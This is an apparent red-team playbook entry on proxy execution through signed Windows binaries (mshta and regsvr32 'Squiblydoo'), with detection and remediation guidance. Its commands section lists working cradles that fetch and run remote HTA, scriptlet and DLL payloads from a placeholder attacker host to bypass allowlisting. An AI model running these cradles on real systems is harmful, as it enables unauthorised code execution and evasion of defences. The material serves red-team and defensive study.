---
id: EXE-MSHTA-REGSVR32
title: "Proxy Execution via mshta & regsvr32 (Squiblydoo)"
category: execution
attack: ["T1218.005", "T1218.010", "T1059.007"]
platforms: ["windows"]
tags: ["mshta", "regsvr32", "squiblydoo", "hta", "lolbin"]
tools: ["mshta", "regsvr32"]
risk: high
---
# Proxy Execution via mshta & regsvr32 (Squiblydoo)

> **ATT&CK:** T1218.005, T1218.010, T1059.007 · **Category:** Execution · **Platforms:** windows · **OPSEC risk:** high

## Overview

mshta.exe and regsvr32.exe are signed Windows binaries that can execute remote scripts, letting an attacker proxy code execution through a trusted process. mshta runs HTA applications and inline VBScript/JScript; regsvr32's 'Squiblydoo' technique loads a remote scriptlet (.sct) via scrobj.dll without registering anything. Both are used on engagements to run a stager under a LOLBin so it bypasses allowlists that trust system binaries.

## Commands

```bash
# Execute a remote HTA application directly (T1218.005).
mshta http://<LHOST>/<PAYLOAD>.hta
# Inline VBScript cradle that pulls a remote scriptlet via mshta.
mshta vbscript:Close(Execute("GetObject(""script:http://<LHOST>/<PAYLOAD>.sct"")"))
# Inline JScript variant (T1059.007) using mshta.
mshta "javascript:a=GetObject('script:http://<LHOST>/<PAYLOAD>.sct').Exec();close();"
# Squiblydoo: regsvr32 loads a remote .sct scriptlet with no local registration (T1218.010).
regsvr32 /s /n /u /i:http://<LHOST>/<PAYLOAD>.sct scrobj.dll
# Local-file variant when outbound HTTP from regsvr32 is blocked.
regsvr32 /s /i:C:\Windows\Temp\<PAYLOAD>.sct scrobj.dll
# Execute a local malicious DLL's DllRegisterServer via regsvr32.
regsvr32 /s C:\Windows\Temp\<PAYLOAD>.dll
```

## Detection & OPSEC

High-signal because the abuse is well-characterised. Sysmon EID 1 / Security 4688 capture mshta.exe or regsvr32.exe with tell-tale arguments (`scrobj.dll`, `/i:http`, `.sct`, `.hta`, inline `vbscript:`/`javascript:`), and an unusual parent (Office app, wscript, cmd) is a strong indicator. Sysmon EID 3 showing regsvr32.exe or mshta.exe making an outbound connection is highly anomalous - regsvr32 rarely talks to the internet legitimately. AMSI inspects the scriptlet/HTA content, and image-load events (EID 7) show scrobj.dll loading. The 'Squiblydoo' pattern is signatured by most EDR.

## Remediation

Use WDAC/AppLocker to block mshta.exe and regsvr32.exe for standard users and from untrusted paths, and disable mshta where HTA support is not required. Enable Microsoft Defender ASR rules that block executable/script content and process creation from Office. Alert on mshta/regsvr32 with http(s) arguments or `.sct`/`.hta`/`scrobj.dll` on the command line, and on these binaries making any outbound network connection. Enforce egress filtering so remote scriptlets cannot be fetched, keep AMSI/Defender current, and hunt for Office or script hosts as the parent of these processes.

## References

- https://attack.mitre.org/techniques/T1218/005/
- https://attack.mitre.org/techniques/T1218/010/
- https://lolbas-project.github.io/lolbas/Binaries/Regsvr32/

